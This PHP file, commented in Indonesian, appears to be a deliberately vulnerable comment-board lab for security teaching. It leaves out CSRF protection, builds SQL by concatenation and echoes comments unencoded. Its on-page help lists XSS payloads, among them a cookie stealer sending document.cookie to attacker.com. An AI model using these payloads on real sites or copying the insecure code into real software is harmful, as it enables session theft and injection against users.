<?php
include 'config.php';

// TIDAK ADA proteksi CSRF
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $comment = $_POST['comment'];
    $user_id = isset($_SESSION['user_id']) ? $_SESSION['user_id'] : 1;
    
    // Escape single quotes untuk hindari error SQL (tetap rentan XSS)
    $comment = str_replace("'", "\\'", $comment);
    
    // KERENTANAN: Input langsung dimasukkan tanpa sanitasi
    $sql = "INSERT INTO comments (user_id, comment) VALUES ('$user_id', '$comment')";
    
    if ($conn->query($sql)) {
        $message = "Komentar berhasil diposting!";
    } else {
        $message = "Error: " . $conn->error;
    }
}

// Ambil semua komentar
$sql = "SELECT c.*, u.username FROM comments c LEFT JOIN users u ON c.user_id = u.id ORDER BY c.created_at DESC";
$result = $conn->query($sql);
?>
<!DOCTYPE html>
<html lang="id">
<head>
    <title>Sistem Komentar Rentan</title>
    <link rel="stylesheet" href="assets/style.css">
</head>
<body>
    <div class="container">
        <h1>💬 SISTEM KOMENTAR RENTAN</h1>
        
        <div class="comment-form">
            <h2>Posting Komentar</h2>
            
            <?php if (isset($message)): ?>
                <div class="alert info"><?php echo $message; ?></div>
            <?php endif; ?>
            
            <form method="POST">
                <div class="form-group">
                    <label>Komentar Anda:</label>
                    <textarea name="comment" rows="4" placeholder="Tulis komentar..." required></textarea>
                </div>
                
                <button type="submit">Posting Komentar</button>
            </form>
            
            <div class="vuln-info">
                <h3>🚨 KERENTANAN: CROSS-SITE SCRIPTING (XSS)</h3>
                <p>Komentar ditampilkan tanpa sanitasi. Coba posting payload berikut:</p>
                
                <h4>Payload XSS Sederhana:</h4>
                <code>&lt;script&gt;alert("Serangan XSS!")&lt;/script&gt;</code><br>
                <code>&lt;img src=x onerror=alert("Hacked")&gt;</code><br>
                <code>&lt;svg onload=alert(1)&gt;</code>
                
                <h4>Cookie Stealer (Simulasi):</h4>
                <code>&lt;script&gt;document.location="http://attacker.com/steal?cookie="+document.cookie&lt;/script&gt;</code>
                
                <p><strong>Catatan:</strong> Gunakan tanda kutip ganda (") bukan tunggal (') untuk hindari error SQL.</p>
            </div>
            
            <hr>
            
            <h2>Komentar Terbaru</h2>
            <div class="comments-list">
                <?php while ($row = $result->fetch_assoc()): ?>
                    <div class="comment">
                        <strong><?php echo $row['username']; ?>:</strong>
                        <div class="comment-text">
                            <!-- KERENTANAN: Output langsung tanpa encoding -->
                            <?php echo $row['comment']; ?>
                        </div>
                        <small><?php echo $row['created_at']; ?></small>
                    </div>
                <?php endwhile; ?>
            </div>
            
            <p><a href="index.php">← Kembali ke Beranda</a></p>
        </div>
    </div>
</body>
</html>